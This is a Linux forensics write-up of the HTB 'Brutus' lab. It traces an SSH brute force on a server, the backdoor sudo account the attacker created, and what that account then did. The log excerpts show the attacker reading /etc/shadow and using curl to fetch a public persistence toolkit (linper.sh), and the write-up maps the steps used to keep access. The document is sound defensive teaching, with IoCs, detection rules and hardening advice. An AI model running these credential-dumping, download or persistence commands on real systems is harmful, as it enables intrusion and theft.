# HTB Sherlock – Brutus | Linux DFIR: SSH Brute Force to Persistence

**Author:** Ilyas Daouda · **Difficulty:** Very Easy · **Category:** DFIR (Linux log analysis)
**Artifacts:** `auth.log`, `wtmp`, `utmp.py` · **Tools:** PowerShell (`Select-String`), Python

---

## TL;DR

An internet-facing Confluence server was brute-forced over SSH from a single IP address (`65.2.161.68`). The attacker guessed the `root` password in about 10 seconds, logged in manually one minute later, created a backdoor account (`cyberjunkie`) with sudo rights, then used it to dump `/etc/shadow` and download a Linux persistence toolkit (`linper.sh`). The whole intrusion took less than 9 minutes and was fully reconstructed from `auth.log` and `wtmp`.

---

## Scenario

A Confluence server was compromised through its SSH service. The goal is to reconstruct the attack from authentication logs: identify the attacker, the compromised account, the attacker's actions after login, and their persistence mechanism.

## Artifacts

| Artifact | What it contains | How I read it |
|---|---|---|
| `auth.log` | Text log of authentication events: SSH logins, PAM sessions, account changes, sudo commands | `Select-String` (PowerShell equivalent of `grep`) |
| `wtmp` | **Binary** record of successful logins, logouts and reboots | `utmp.py` parser provided with the challenge |
| `utmp.py` | Python script converting `utmp`/`wtmp` records into tab-separated text | `python utmp.py wtmp` |

## Methodology

1. **Triage `auth.log` by event type** rather than reading it line by line: failed logins, successful logins, session opening/closing, account management, sudo commands.
2. **Separate attacker activity from legitimate activity** by source IP and behaviour (rate, usernames, session length).
3. **Parse `wtmp`** to get the precise terminal login times, forcing the output to UTC.
4. **Correlate both sources** using timestamps, PIDs and session numbers.
5. **Build a timeline**, map each step to MITRE ATT&CK, and derive IoCs and recommendations.

---

## Investigation

### 1. Brute force phase

Counting failed passwords per source IP:

```powershell
Select-String "Failed password" auth.log |
  ForEach-Object { if ($_.Line -match 'from ([\d.]+)') { $matches[1] } } |
  Group-Object | Select-Object Count, Name
```

```
Count Name
----- ----
   48 65.2.161.68
```

All **48 failed attempts** come from **`65.2.161.68`**, between 06:31:31 and 06:31:44. Several indicators point to an automated, parallelised tool:

- Dozens of attempts **within the same second**, on different source ports.
- A **username dictionary**: `admin`, `backup`, `server_adm`, `svc_account`, then `root`.
- sshd itself triggered **MaxStartups throttling** (`beginning MaxStartups throttling`), dropping 21 concurrent connections.

### 2. Initial access: legitimate admin vs. attacker

```powershell
Select-String "Accepted" auth.log
```

```
06:19:54  Accepted password for root from 203.101.190.9
06:31:40  Accepted password for root from 65.2.161.68
06:32:44  Accepted password for root from 65.2.161.68
06:37:34  Accepted password for cyberjunkie from 65.2.161.68
```

`203.101.190.9` is **not** the attacker: it has logged in regularly since January 2024 (confirmed in `wtmp`) and authenticated before the attack started. It is the legitimate administrator.

The attacker's **brute force succeeded on `root`** at 06:31:40.

### 3. Automated session vs. manual session

```powershell
Select-String "Accepted|New session|session closed" auth.log | Select-String -NotMatch "CRON"
```

| Session | Opened | Closed | Interpretation |
|---|---|---|---|
| 34 | 06:31:40 | 06:31:40 | Opened and closed in the same second: the brute force tool validating the password |
| **37** | **06:32:44** | **06:37:24** | ~5 minutes long: the **attacker's manual, interactive session** |
| 49 | 06:37:34 | – | Login with the backdoor account `cyberjunkie` |

Sessions were correlated through the sshd PID: session 37 is opened and closed by `sshd[2491]`.

To get the exact terminal login time, I parsed `wtmp`. The script uses the local time zone of the analyst's machine, so I forced it to UTC instead of converting manually:

```powershell
$env:TZ="UTC"; python utmp.py wtmp
```

```
"USER"  "2549"  "pts/1"  "root"         "65.2.161.68"  ...  "2024/03/06 06:32:45"
"DEAD"  "2491"  "pts/1"  ""             ""             ...  "2024/03/06 06:37:24"
"USER"  "2667"  "pts/1"  "cyberjunkie"  "65.2.161.68"  ...  "2024/03/06 06:37:35"
```

The manual login happened at **2024-03-06 06:32:45 UTC**, one second after authentication in `auth.log` (06:32:44). This gap is expected: authentication and terminal session creation are two distinct events.

### 4. Persistence: backdoor account

```powershell
Select-String "useradd|usermod|groupadd|passwd" auth.log
```

```
06:34:18  useradd: new user: name=cyberjunkie, UID=1002, GID=1002, home=/home/cyberjunkie, shell=/bin/bash
06:34:26  passwd: password changed for cyberjunkie
06:35:15  usermod: add 'cyberjunkie' to group 'sudo'
```

During session 37, the attacker created a local account **`cyberjunkie`**, set its password, and added it to the **`sudo`** group, giving it full root privileges. They then logged out of `root` and logged back in as `cyberjunkie`, a classic way to keep access even if the root password is changed.

### 5. Actions on objectives

```powershell
Select-String "sudo:.*COMMAND" auth.log
```

```
06:37:57  cyberjunkie : USER=root ; COMMAND=/usr/bin/cat /etc/shadow
06:39:38  cyberjunkie : USER=root ; COMMAND=/usr/bin/curl https://raw.githubusercontent.com/montysecurity/linper/main/linper.sh
```

1. **`cat /etc/shadow`**: the attacker read the password hashes of all local accounts, for offline cracking.
2. **`curl .../linper.sh`**: download of **linper**, a public Linux persistence toolkit that automates multiple persistence techniques (cron jobs, shell profiles, services…).

`auth.log` only shows commands run through `sudo`; what the attacker did with linper afterwards would require other artifacts (bash history, cron files, systemd units).

---

## Attack timeline (UTC, 2024-03-06)

| Time | Event | Source |
|---|---|---|
| 06:19:54 | Legitimate admin logs in as `root` from `203.101.190.9` | auth.log, wtmp |
| 06:31:31 | Start of SSH brute force from `65.2.161.68` (username dictionary) | auth.log |
| 06:31:31 | sshd starts MaxStartups throttling | auth.log |
| 06:31:40 | Brute force succeeds on `root` (session 34, closed immediately) | auth.log |
| 06:32:44 | Attacker authenticates manually as `root` (session 37) | auth.log |
| 06:32:45 | Interactive terminal session opened on `pts/1` | wtmp |
| 06:34:18 | Account `cyberjunkie` created | auth.log |
| 06:35:15 | `cyberjunkie` added to `sudo` group | auth.log |
| 06:37:24 | Root session 37 ends | auth.log, wtmp |
| 06:37:34 | Attacker logs in as `cyberjunkie` (session 49) | auth.log, wtmp |
| 06:37:57 | `sudo cat /etc/shadow` | auth.log |
| 06:39:38 | `sudo curl` download of `linper.sh` | auth.log |

## MITRE ATT&CK mapping

| Tactic | Technique | ID | Evidence |
|---|---|---|---|
| Credential Access | Brute Force: Password Guessing | T1110.001 | 48 failed SSH logins from one IP in 13 s |
| Initial Access | Valid Accounts: Local Accounts | T1078.003 | Successful `root` login with the guessed password |
| Persistence | Create Account: Local Account | T1136.001 | `useradd cyberjunkie` |
| Persistence / Privilege Escalation | Account Manipulation | T1098 | `cyberjunkie` added to `sudo` group |
| Credential Access | OS Credential Dumping: /etc/passwd and /etc/shadow | T1003.008 | `sudo cat /etc/shadow` |
| Command and Control | Ingress Tool Transfer | T1105 | `curl` download of `linper.sh` |

## Indicators of Compromise

| Type | Value |
|---|---|
| IPv4 | `65.2.161.68` |
| Account | `cyberjunkie` (UID/GID 1002, member of `sudo`) |
| URL | `https://raw.githubusercontent.com/montysecurity/linper/main/linper.sh` |
| Tool | linper (Linux persistence toolkit) |

---

## Recommendations

**Immediate response**
- Isolate the server, block `65.2.161.68`, delete or disable `cyberjunkie`.
- **Reset every local password**: `/etc/shadow` was read, so all hashes must be considered compromised.
- Hunt for linper persistence: crontabs, `~/.bashrc` / `/etc/profile`, systemd units, SSH `authorized_keys`, new SUID binaries. If in doubt, rebuild the server.

**Hardening**
- Disable root login over SSH (`PermitRootLogin no`) and password authentication (`PasswordAuthentication no`); use SSH keys only.
- Do not expose SSH to the internet: restrict it to a VPN or bastion, or allow-list admin IPs.
- Deploy `fail2ban` (or equivalent) to block IPs after repeated failures.

**Detection (SIEM rules)**
- Burst of SSH authentication failures from a single IP, followed by a success from the same IP.
- Local account creation (`useradd`) and addition to `sudo`/`wheel` groups.
- `sudo` access to `/etc/shadow`, and `curl`/`wget` executed through `sudo`.

---

## Key takeaways

- **Count before you read**: aggregating events by IP or type surfaces the attacker immediately, far faster than scrolling through the log.
- **Authentication ≠ login**: `auth.log` and `wtmp` record different moments of the same connection; correlating them (PID, session number, timestamps) is what makes the timeline reliable.
- **Watch the time zone**: parsers often display timestamps in the analyst's local time. Forcing UTC avoids off-by-one-hour mistakes in the timeline.
- **`wtmp` is binary**: it cannot be read in a text editor and needs a parser (`last`, `utmpdump`, or a script).
- **`auth.log` is richer than it looks**: beyond brute force, it reveals account manipulation, privilege escalation and part of the commands executed.

---

### Appendix – Linux (bash) equivalents

```bash
grep "Failed password" auth.log | grep -oE "from [0-9.]+" | sort | uniq -c
grep "Accepted" auth.log
grep -E "Accepted|New session|session closed" auth.log | grep -v CRON
grep -E "useradd|usermod|groupadd|passwd" auth.log
grep "sudo:.*COMMAND" auth.log
TZ=UTC python3 utmp.py wtmp      # or: utmpdump wtmp / last -f wtmp
```
